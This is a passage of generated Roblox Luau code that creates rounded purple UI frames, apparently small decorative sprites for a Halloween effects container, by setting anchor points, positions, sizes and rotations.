G.Frame_276 = Instance.new("Frame")
G.Frame_276.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_276.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_276.BorderSizePixel = 0
G.Frame_276.Position = UDim2.new(0.5, -5, 0.5, -1)
G.Frame_276.Size = UDim2.new(0, 2, 0, 1)
G.Frame_276.Parent = G.Frame_273

-- UICorner_193 (UICorner)
G.UICorner_193 = Instance.new("UICorner")
G.UICorner_193.CornerRadius = UDim.new(0, 9999)
G.UICorner_193.Parent = G.Frame_276

-- Frame_277 (Frame)
G.Frame_277 = Instance.new("Frame")
G.Frame_277.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_277.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_277.BorderSizePixel = 0
G.Frame_277.Position = UDim2.new(0, 2, 0, 1)
G.Frame_277.Rotation = -165.96376037597656
G.Frame_277.Size = UDim2.new(0, 6, 0, 0)
G.Frame_277.Parent = G.Frame_273

-- Frame_278 (Frame)
G.Frame_278 = Instance.new("Frame")
G.Frame_278.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_278.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_278.BorderSizePixel = 0
G.Frame_278.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_278.Rotation = 18
G.Frame_278.Size = UDim2.new(0, 0, 0, 1)
G.Frame_278.ZIndex = 2
G.Frame_278.Parent = G.Frame_270

-- Frame_279 (Frame)
G.Frame_279 = Instance.new("Frame")
G.Frame_279.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_279.BackgroundTransparency = 1
G.Frame_279.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_279.Size = UDim2.new(0, 11, 0, 5)
G.Frame_279.Parent = G.Frame_270

-- Frame_280 (Frame)
G.Frame_280 = Instance.new("Frame")
G.Frame_280.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_280.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_280.BorderSizePixel = 0
G.Frame_280.Position = UDim2.new(0.5, 1, 0.5, 0)
G.Frame_280.Size = UDim2.new(0, 3, 0, 2)
G.Frame_280.Parent = G.Frame_279

-- UICorner_194 (UICorner)
G.UICorner_194 = Instance.new("UICorner")
G.UICorner_194.CornerRadius = UDim.new(0, 9999)
G.UICorner_194.Parent = G.Frame_280

-- Frame_281 (Frame)
G.Frame_281 = Instance.new("Frame")
G.Frame_281.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_281.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_281.BorderSizePixel = 0
G.Frame_281.Position = UDim2.new(0.5, 3, 0.5, 0)
G.Frame_281.Size = UDim2.new(0, 2, 0, 2)
G.Frame_281.Parent = G.Frame_279

-- UICorner_195 (UICorner)
G.UICorner_195 = Instance.new("UICorner")
G.UICorner_195.CornerRadius = UDim.new(0, 9999)
G.UICorner_195.Parent = G.Frame_281

-- Frame_282 (Frame)
G.Frame_282 = Instance.new("Frame")
G.Frame_282.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_282.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_282.BorderSizePixel = 0
G.Frame_282.Position = UDim2.new(0.5, 5, 0.5, -1)
G.Frame_282.Size = UDim2.new(0, 2, 0, 1)
G.Frame_282.Parent = G.Frame_279

-- UICorner_196 (UICorner)
G.UICorner_196 = Instance.new("UICorner")
G.UICorner_196.CornerRadius = UDim.new(0, 9999)
G.UICorner_196.Parent = G.Frame_282

-- Frame_283 (Frame)
G.Frame_283 = Instance.new("Frame")
G.Frame_283.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_283.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_283.BorderSizePixel = 0
G.Frame_283.Position = UDim2.new(0, 8, 0, 1)
G.Frame_283.Rotation = -14.036243438720703
G.Frame_283.Size = UDim2.new(0, 6, 0, 0)
G.Frame_283.Parent = G.Frame_279

-- Frame_284 (Frame)
G.Frame_284 = Instance.new("Frame")
G.Frame_284.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_284.BackgroundTransparency = 1
G.Frame_284.Size = UDim2.new(0, 15, 0, 7)
G.Frame_284.Visible = false
G.Frame_284.ZIndex = 6
G.Frame_284.Parent = G.HalloweenFx

-- Frame_285 (Frame)
G.Frame_285 = Instance.new("Frame")
G.Frame_285.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_285.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_285.BorderSizePixel = 0
G.Frame_285.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_285.Size = UDim2.new(0, 3, 0, 4)
G.Frame_285.ZIndex = 2
G.Frame_285.Parent = G.Frame_284

-- UICorner_197 (UICorner)
G.UICorner_197 = Instance.new("UICorner")
G.UICorner_197.CornerRadius = UDim.new(0, 9999)
G.UICorner_197.Parent = G.Frame_285

-- Frame_286 (Frame)
G.Frame_286 = Instance.new("Frame")
G.Frame_286.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_286.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_286.BorderSizePixel = 0
G.Frame_286.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_286.Rotation = -18
G.Frame_286.Size = UDim2.new(0, 1, 0, 1)
G.Frame_286.ZIndex = 2
G.Frame_286.Parent = G.Frame_284

-- Frame_287 (Frame)
G.Frame_287 = Instance.new("Frame")
G.Frame_287.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_287.BackgroundTransparency = 1
G.Frame_287.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_287.Size = UDim2.new(0, 14, 0, 6)
G.Frame_287.Parent = G.Frame_284

-- Frame_288 (Frame)
G.Frame_288 = Instance.new("Frame")
G.Frame_288.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_288.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_288.BorderSizePixel = 0
G.Frame_288.Position = UDim2.new(0.5, -1, 0.5, 0)
G.Frame_288.Size = UDim2.new(0, 4, 0, 3)
G.Frame_288.Parent = G.Frame_287

-- UICorner_198 (UICorner)
G.UICorner_198 = Instance.new("UICorner")
G.UICorner_198.CornerRadius = UDim.new(0, 9999)
G.UICorner_198.Parent = G.Frame_288

-- Frame_289 (Frame)
G.Frame_289 = Instance.new("Frame")
G.Frame_289.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_289.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_289.BorderSizePixel = 0
G.Frame_289.Position = UDim2.new(0.5, -4, 0.5, 0)
G.Frame_289.Size = UDim2.new(0, 3, 0, 3)
G.Frame_289.Parent = G.Frame_287

-- UICorner_199 (UICorner)
G.UICorner_199 = Instance.new("UICorner")
G.UICorner_199.CornerRadius = UDim.new(0, 9999)
G.UICorner_199.Parent = G.Frame_289

-- Frame_290 (Frame)
G.Frame_290 = Instance.new("Frame")
G.Frame_290.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_290.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_290.BorderSizePixel = 0
G.Frame_290.Position = UDim2.new(0.5, -6, 0.5, -1)
G.Frame_290.Size = UDim2.new(0, 3, 0, 2)
G.Frame_290.Parent = G.Frame_287

-- UICorner_200 (UICorner)
G.UICorner_200 = Instance.new("UICorner")
G.UICorner_200.CornerRadius = UDim.new(0, 9999)
G.UICorner_200.Parent = G.Frame_290

-- Frame_291 (Frame)
G.Frame_291 = Instance.new("Frame")
G.Frame_291.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_291.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_291.BorderSizePixel = 0
G.Frame_291.Position = UDim2.new(0, 3, 0, 1)
G.Frame_291.Rotation = -165.96376037597656
G.Frame_291.Size = UDim2.new(0, 7, 0, 0)
G.Frame_291.Parent = G.Frame_287

-- Frame_292 (Frame)
G.Frame_292 = Instance.new("Frame")
G.Frame_292.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_292.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_292.BorderSizePixel = 0
G.Frame_292.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_292.Rotation = 18
G.Frame_292.Size = UDim2.new(0, 1, 0, 1)
G.Frame_292.ZIndex = 2
G.Frame_292.Parent = G.Frame_284

-- Frame_293 (Frame)
G.Frame_293 = Instance.new("Frame")
G.Frame_293.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_293.BackgroundTransparency = 1
G.Frame_293.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_293.Size = UDim2.new(0, 14, 0, 6)
G.Frame_293.Parent = G.Frame_284

-- Frame_294 (Frame)
G.Frame_294 = Instance.new("Frame")
G.Frame_294.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_294.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_294.BorderSizePixel = 0
G.Frame_294.Position = UDim2.new(0.5, 1, 0.5, 0)
G.Frame_294.Size = UDim2.new(0, 4, 0, 3)
G.Frame_294.Parent = G.Frame_293

-- UICorner_201 (UICorner)
G.UICorner_201 = Instance.new("UICorner")
G.UICorner_201.CornerRadius = UDim.new(0, 9999)
G.UICorner_201.Parent = G.Frame_294

-- Frame_295 (Frame)
G.Frame_295 = Instance.new("Frame")
G.Frame_295.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_295.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_295.BorderSizePixel = 0
G.Frame_295.Position = UDim2.new(0.5, 4, 0.5, 0)
G.Frame_295.Size = UDim2.new(0, 3, 0, 3)
G.Frame_295.Parent = G.Frame_293

-- UICorner_202 (UICorner)
G.UICorner_202 = Instance.new("UICorner")
G.UICorner_202.CornerRadius = UDim.new(0, 9999)
G.UICorner_202.Parent = G.Frame_295

-- Frame_296 (Frame)
G.Frame_296 = Instance.new("Frame")
G.Frame_296.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_296.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_296.BorderSizePixel = 0
G.Frame_296.Position = UDim2.new(0.5, 6, 0.5, -1)
G.Frame_296.Size = UDim2.new(0, 3, 0, 2)
G.Frame_296.Parent = G.Frame_293

-- UICorner_203 (UICorner)
G.UICorner_203 = Instance.new("UICorner")
G.UICorner_203.CornerRadius = UDim.new(0, 9999)
G.UICorner_203.Parent = G.Frame_296

-- Frame_297 (Frame)
G.Frame_297 = Instance.new("Frame")
G.Frame_297.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_297.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_297.BorderSizePixel = 0
G.Frame_297.Position = UDim2.new(0, 10, 0, 1)
G.Frame_297.Rotation = -14.036243438720703
G.Frame_297.Size = UDim2.new(0, 7, 0, 0)
G.Frame_297.Parent = G.Frame_293

-- Frame_298 (Frame)
G.Frame_298 = Instance.new("Frame")
G.Frame_298.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_298.BackgroundTransparency = 1
G.Frame_298.Size = UDim2.new(0, 17, 0, 8)
G.Frame_298.Visible = false
G.Frame_298.ZIndex = 6
G.Frame_298.Parent = G.HalloweenFx

-- Frame_299 (Frame)
G.Frame_299 = Instance.new("Frame")
G.Frame_299.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_299.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_299.BorderSizePixel = 0
G.Frame_299.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_299.Size = UDim2.new(0, 3, 0, 5)
G.Frame_299.ZIndex = 2
G.Frame_299.Parent = G.Frame_298

-- UICorner_204 (UICorner)
G.UICorner_204 = Instance.new("UICorner")
G.UICorner_204.CornerRadius = UDim.new(0, 9999)
G.UICorner_204.Parent = G.Frame_299

-- Frame_300 (Frame)
G.Frame_300 = Instance.new("Frame")
G.Frame_300.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_300.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_300.BorderSizePixel = 0
G.Frame_300.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_300.Rotation = -18
G.Frame_300.Size = UDim2.new(0, 1, 0, 2)
G.Frame_300.ZIndex = 2
G.Frame_300.Parent = G.Frame_298

-- Frame_301 (Frame)
G.Frame_301 = Instance.new("Frame")
G.Frame_301.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_301.BackgroundTransparency = 1
G.Frame_301.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_301.Size = UDim2.new(0, 16, 0, 6)
G.Frame_301.Parent = G.Frame_298

-- Frame_302 (Frame)
G.Frame_302 = Instance.new("Frame")
G.Frame_302.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_302.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_302.BorderSizePixel = 0
G.Frame_302.Position = UDim2.new(0.5, -2, 0.5, 0)
G.Frame_302.Size = UDim2.new(0, 4, 0, 4)
G.Frame_302.Parent = G.Frame_301

-- UICorner_205 (UICorner)
G.UICorner_205 = Instance.new("UICorner")
G.UICorner_205.CornerRadius = UDim.new(0, 9999)
G.UICorner_205.Parent = G.Frame_302

-- Frame_303 (Frame)
G.Frame_303 = Instance.new("Frame")
G.Frame_303.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_303.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_303.BorderSizePixel = 0
G.Frame_303.Position = UDim2.new(0.5, -4, 0.5, 0)
G.Frame_303.Size = UDim2.new(0, 4, 0, 3)
G.Frame_303.Parent = G.Frame_301

-- UICorner_206 (UICorner)
G.UICorner_206 = Instance.new("UICorner")
G.UICorner_206.CornerRadius = UDim.new(0, 9999)
G.UICorner_206.Parent = G.Frame_303

-- Frame_304 (Frame)
G.Frame_304 = Instance.new("Frame")
G.Frame_304.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_304.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_304.BorderSizePixel = 0
G.Frame_304.Position = UDim2.new(0.5, -6, 0.5, -1)
G.Frame_304.Size = UDim2.new(0, 3, 0, 2)
G.Frame_304.Parent = G.Frame_301

-- UICorner_207 (UICorner)
G.UICorner_207 = Instance.new("UICorner")
G.UICorner_207.CornerRadius = UDim.new(0, 9999)
G.UICorner_207.Parent = G.Frame_304

-- Frame_305 (Frame)
G.Frame_305 = Instance.new("Frame")
G.Frame_305.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_305.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_305.BorderSizePixel = 0
G.Frame_305.Position = UDim2.new(0, 4, 0, 1)
G.Frame_305.Rotation = -165.96376037597656
G.Frame_305.Size = UDim2.new(0, 8, 0, 0)
G.Frame_305.Parent = G.Frame_301

-- Frame_306 (Frame)
G.Frame_306 = Instance.new("Frame")
G.Frame_306.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_306.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_306.BorderSizePixel = 0
G.Frame_306.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_306.Rotation = 18
G.Frame_306.Size = UDim2.new(0, 1, 0, 2)
G.Frame_306.ZIndex = 2
G.Frame_306.Parent = G.Frame_298

-- Frame_307 (Frame)
G.Frame_307 = Instance.new("Frame")
G.Frame_307.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_307.BackgroundTransparency = 1
G.Frame_307.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_307.Size = UDim2.new(0, 16, 0, 6)
G.Frame_307.Parent = G.Frame_298

-- Frame_308 (Frame)
G.Frame_308 = Instance.new("Frame")
G.Frame_308.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_308.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_308.BorderSizePixel = 0
G.Frame_308.Position = UDim2.new(0.5, 2, 0.5, 0)
G.Frame_308.Size = UDim2.new(0, 4, 0, 4)
G.Frame_308.Parent = G.Frame_307

-- UICorner_208 (UICorner)
G.UICorner_208 = Instance.new("UICorner")
G.UICorner_208.CornerRadius = UDim.new(0, 9999)
G.UICorner_208.Parent = G.Frame_308

-- Frame_309 (Frame)
G.Frame_309 = Instance.new("Frame")
G.Frame_309.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_309.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_309.BorderSizePixel = 0
G.Frame_309.Position = UDim2.new(0.5, 4, 0.5, 0)
G.Frame_309.Size = UDim2.new(0, 4, 0, 3)
G.Frame_309.Parent = G.Frame_307

-- UICorner_209 (UICorner)
G.UICorner_209 = Instance.new("UICorner")
G.UICorner_209.CornerRadius = UDim.new(0, 9999)
G.UICorner_209.Parent = G.Frame_309

-- Frame_310 (Frame)
G.Frame_310 = Instance.new("Frame")
G.Frame_310.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_310.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_310.BorderSizePixel = 0
G.Frame_310.Position = UDim2.new(0.5, 6, 0.5, -1)
G.Frame_310.Size = UDim2.new(0, 3, 0, 2)
G.Frame_310.Parent = G.Frame_307

-- UICorner_210 (UICorner)
G.UICorner_210 = Instance.new("UICorner")
G.UICorner_210.CornerRadius = UDim.new(0, 9999)
G.UICorner_210.Parent = G.Frame_310

-- Frame_311 (Frame)
G.Frame_311 = Instance.new("Frame")
G.Frame_311.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_311.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_311.BorderSizePixel = 0
G.Frame_311.Position = UDim2.new(0, 12, 0, 1)
G.Frame_311.Rotation = -14.036243438720703
G.Frame_311.Size = UDim2.new(0, 8, 0, 0)
G.Frame_311.Parent = G.Frame_307

-- Frame_312 (Frame)
G.Frame_312 = Instance.new("Frame")
G.Frame_312.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_312.BackgroundTransparency = 1
G.Frame_312.Size = UDim2.new(0, 19, 0, 9)
G.Frame_312.Visible = false
G.Frame_312.ZIndex = 6
G.Frame_312.Parent = G.HalloweenFx

-- Frame_313 (Frame)
G.Frame_313 = Instance.new("Frame")
G.Frame_313.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_313.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_313.BorderSizePixel = 0
G.Frame_313.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_313.Size = UDim2.new(0, 3, 0, 5)
G.Frame_313.ZIndex = 2
G.Frame_313.Parent = G.Frame_312

-- UICorner_211 (UICorner)
G.UICorner_211 = Instance.new("UICorner")
G.UICorner_211.CornerRadius = UDim.new(0, 9999)
G.UICorner_211.Parent = G.Frame_313

-- Frame_314 (Frame)
G.Frame_314 = Instance.new("Frame")
G.Frame_314.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_314.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_314.BorderSizePixel = 0
G.Frame_314.Position = UDim2.new(0.5, -1, 0.55000001192092896, -1)
G.Frame_314.Rotation = -18
G.Frame_314.Size = UDim2.new(0, 1, 0, 2)
G.Frame_314.ZIndex = 2
G.Frame_314.Parent = G.Frame_312

-- Frame_315 (Frame)
G.Frame_315 = Instance.new("Frame")
G.Frame_315.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_315.BackgroundTransparency = 1
G.Frame_315.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_315.Size = UDim2.new(0, 18, 0, 7)
G.Frame_315.Parent = G.Frame_312

-- Frame_316 (Frame)
G.Frame_316 = Instance.new("Frame")
G.Frame_316.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_316.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_316.BorderSizePixel = 0
G.Frame_316.Position = UDim2.new(0.5, -2, 0.5, 0)
G.Frame_316.Size = UDim2.new(0, 5, 0, 4)
G.Frame_316.Parent = G.Frame_315

-- UICorner_212 (UICorner)
G.UICorner_212 = Instance.new("UICorner")
G.UICorner_212.CornerRadius = UDim.new(0, 9999)
G.UICorner_212.Parent = G.Frame_316

-- Frame_317 (Frame)
G.Frame_317 = Instance.new("Frame")
G.Frame_317.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_317.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_317.BorderSizePixel = 0
G.Frame_317.Position = UDim2.new(0.5, -5, 0.5, 0)
G.Frame_317.Size = UDim2.new(0, 4, 0, 3)
G.Frame_317.Parent = G.Frame_315

-- UICorner_213 (UICorner)
G.UICorner_213 = Instance.new("UICorner")
G.UICorner_213.CornerRadius = UDim.new(0, 9999)
G.UICorner_213.Parent = G.Frame_317

-- Frame_318 (Frame)
G.Frame_318 = Instance.new("Frame")
G.Frame_318.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_318.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_318.BorderSizePixel = 0
G.Frame_318.Position = UDim2.new(0.5, -7, 0.5, -1)
G.Frame_318.Size = UDim2.new(0, 3, 0, 2)
G.Frame_318.Parent = G.Frame_315

-- UICorner_214 (UICorner)
G.UICorner_214 = Instance.new("UICorner")
G.UICorner_214.CornerRadius = UDim.new(0, 9999)
G.UICorner_214.Parent = G.Frame_318

-- Frame_319 (Frame)
G.Frame_319 = Instance.new("Frame")
G.Frame_319.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_319.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_319.BorderSizePixel = 0
G.Frame_319.Position = UDim2.new(0, 4, 0, 2)
G.Frame_319.Rotation = -165.96376037597656
G.Frame_319.Size = UDim2.new(0, 10, 0, 1)
G.Frame_319.Parent = G.Frame_315

-- Frame_320 (Frame)
G.Frame_320 = Instance.new("Frame")
G.Frame_320.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_320.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_320.BorderSizePixel = 0
G.Frame_320.Position = UDim2.new(0.5, 1, 0.55000001192092896, -1)
G.Frame_320.Rotation = 18
G.Frame_320.Size = UDim2.new(0, 1, 0, 2)
G.Frame_320.ZIndex = 2
G.Frame_320.Parent = G.Frame_312

-- Frame_321 (Frame)
G.Frame_321 = Instance.new("Frame")
G.Frame_321.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_321.BackgroundTransparency = 1
G.Frame_321.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_321.Size = UDim2.new(0, 18, 0, 7)
G.Frame_321.Parent = G.Frame_312

-- Frame_322 (Frame)
G.Frame_322 = Instance.new("Frame")
G.Frame_322.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_322.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_322.BorderSizePixel = 0
G.Frame_322.Position = UDim2.new(0.5, 2, 0.5, 0)
G.Frame_322.Size = UDim2.new(0, 5, 0, 4)
G.Frame_322.Parent = G.Frame_321

-- UICorner_215 (UICorner)
G.UICorner_215 = Instance.new("UICorner")
G.UICorner_215.CornerRadius = UDim.new(0, 9999)
G.UICorner_215.Parent = G.Frame_322

-- Frame_323 (Frame)
G.Frame_323 = Instance.new("Frame")
G.Frame_323.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_323.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_323.BorderSizePixel = 0
G.Frame_323.Position = UDim2.new(0.5, 5, 0.5, 0)
G.Frame_323.Size = UDim2.new(0, 4, 0, 3)
G.Frame_323.Parent = G.Frame_321

-- UICorner_216 (UICorner)
G.UICorner_216 = Instance.new("UICorner")
G.UICorner_216.CornerRadius = UDim.new(0, 9999)
G.UICorner_216.Parent = G.Frame_323

-- Frame_324 (Frame)
G.Frame_324 = Instance.new("Frame")
G.Frame_324.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_324.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_324.BorderSizePixel = 0
G.Frame_324.Position = UDim2.new(0.5, 7, 0.5, -1)
G.Frame_324.Size = UDim2.new(0, 3, 0, 2)
G.Frame_324.Parent = G.Frame_321

-- UICorner_217 (UICorner)
G.UICorner_217 = Instance.new("UICorner")
G.UICorner_217.CornerRadius = UDim.new(0, 9999)
G.UICorner_217.Parent = G.Frame_324

-- Frame_325 (Frame)
G.Frame_325 = Instance.new("Frame")
G.Frame_325.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_325.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_325.BorderSizePixel = 0
G.Frame_325.Position = UDim2.new(0, 13, 0, 2)
G.Frame_325.Rotation = -14.036243438720703
G.Frame_325.Size = UDim2.new(0, 10, 0, 1)
G.Frame_325.Parent = G.Frame_321

-- Frame_326 (Frame)
G.Frame_326 = Instance.new("Frame")
G.Frame_326.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_326.BackgroundTransparency = 1
G.Frame_326.Size = UDim2.new(0, 12, 0, 5)
G.Frame_326.Visible = false
G.Frame_326.ZIndex = 6
G.Frame_326.Parent = G.HalloweenFx

-- Frame_327 (Frame)
G.Frame_327 = Instance.new("Frame")
G.Frame_327.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_327.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_327.BorderSizePixel = 0
G.Frame_327.Position = UDim2.new(0.5, 0, 0.55000001192092896, 0)
G.Frame_327.Size = UDim2.new(0, 2, 0, 3)
G.Frame_327.ZIndex = 2
G.Frame_327.Parent = G.Frame_326

-- UICorner_218 (UICorner)
G.UICorner_218 = Instance.new("UICorner")
G.UICorner_218.CornerRadius = UDim.new(0, 9999)
G.UICorner_218.Parent = G.Frame_327

-- Frame_328 (Frame)
G.Frame_328 = Instance.new("Frame")
G.Frame_328.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_328.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_328.BorderSizePixel = 0
G.Frame_328.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_328.Rotation = -18
G.Frame_328.Size = UDim2.new(0, 0, 0, 1)
G.Frame_328.ZIndex = 2
G.Frame_328.Parent = G.Frame_326

-- Frame_329 (Frame)
G.Frame_329 = Instance.new("Frame")
G.Frame_329.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_329.BackgroundTransparency = 1
G.Frame_329.Position = UDim2.new(0.5, 0, 0.5, 0)
G.Frame_329.Size = UDim2.new(0, 11, 0, 5)
G.Frame_329.Parent = G.Frame_326

-- Frame_330 (Frame)
G.Frame_330 = Instance.new("Frame")
G.Frame_330.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_330.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_330.BorderSizePixel = 0
G.Frame_330.Position = UDim2.new(0.5, -1, 0.5, 0)
G.Frame_330.Size = UDim2.new(0, 3, 0, 2)
G.Frame_330.Parent = G.Frame_329

-- UICorner_219 (UICorner)
G.UICorner_219 = Instance.new("UICorner")
G.UICorner_219.CornerRadius = UDim.new(0, 9999)
G.UICorner_219.Parent = G.Frame_330

-- Frame_331 (Frame)
G.Frame_331 = Instance.new("Frame")
G.Frame_331.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_331.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_331.BorderSizePixel = 0
G.Frame_331.Position = UDim2.new(0.5, -3, 0.5, 0)
G.Frame_331.Size = UDim2.new(0, 2, 0, 2)
G.Frame_331.Parent = G.Frame_329

-- UICorner_220 (UICorner)
G.UICorner_220 = Instance.new("UICorner")
G.UICorner_220.CornerRadius = UDim.new(0, 9999)
G.UICorner_220.Parent = G.Frame_331

-- Frame_332 (Frame)
G.Frame_332 = Instance.new("Frame")
G.Frame_332.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_332.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_332.BorderSizePixel = 0
G.Frame_332.Position = UDim2.new(0.5, -5, 0.5, -1)
G.Frame_332.Size = UDim2.new(0, 2, 0, 1)
G.Frame_332.Parent = G.Frame_329

-- UICorner_221 (UICorner)
G.UICorner_221 = Instance.new("UICorner")
G.UICorner_221.CornerRadius = UDim.new(0, 9999)
G.UICorner_221.Parent = G.Frame_332

-- Frame_333 (Frame)
G.Frame_333 = Instance.new("Frame")
G.Frame_333.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_333.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_333.BorderSizePixel = 0
G.Frame_333.Position = UDim2.new(0, 2, 0, 1)
G.Frame_333.Rotation = -165.96376037597656
G.Frame_333.Size = UDim2.new(0, 6, 0, 0)
G.Frame_333.Parent = G.Frame_329

-- Frame_334 (Frame)
G.Frame_334 = Instance.new("Frame")
G.Frame_334.AnchorPoint = Vector2.new(0.5, 1)
G.Frame_334.BackgroundColor3 = Color3.fromRGB(70, 54, 88)
G.Frame_334.BorderSizePixel = 0
G.Frame_334.Position = UDim2.new(0.5, 0, 0.55000001192092896, -1)
G.Frame_334.Rotation = 18
G.Frame_334.Size = UDim2.new(0, 0, 0, 1)
G.Frame_334.ZIndex = 2
G.Frame_334.Parent = G.Frame_326

-- Frame_335 (Frame)
G.Frame_335 = Instance.new("Frame")
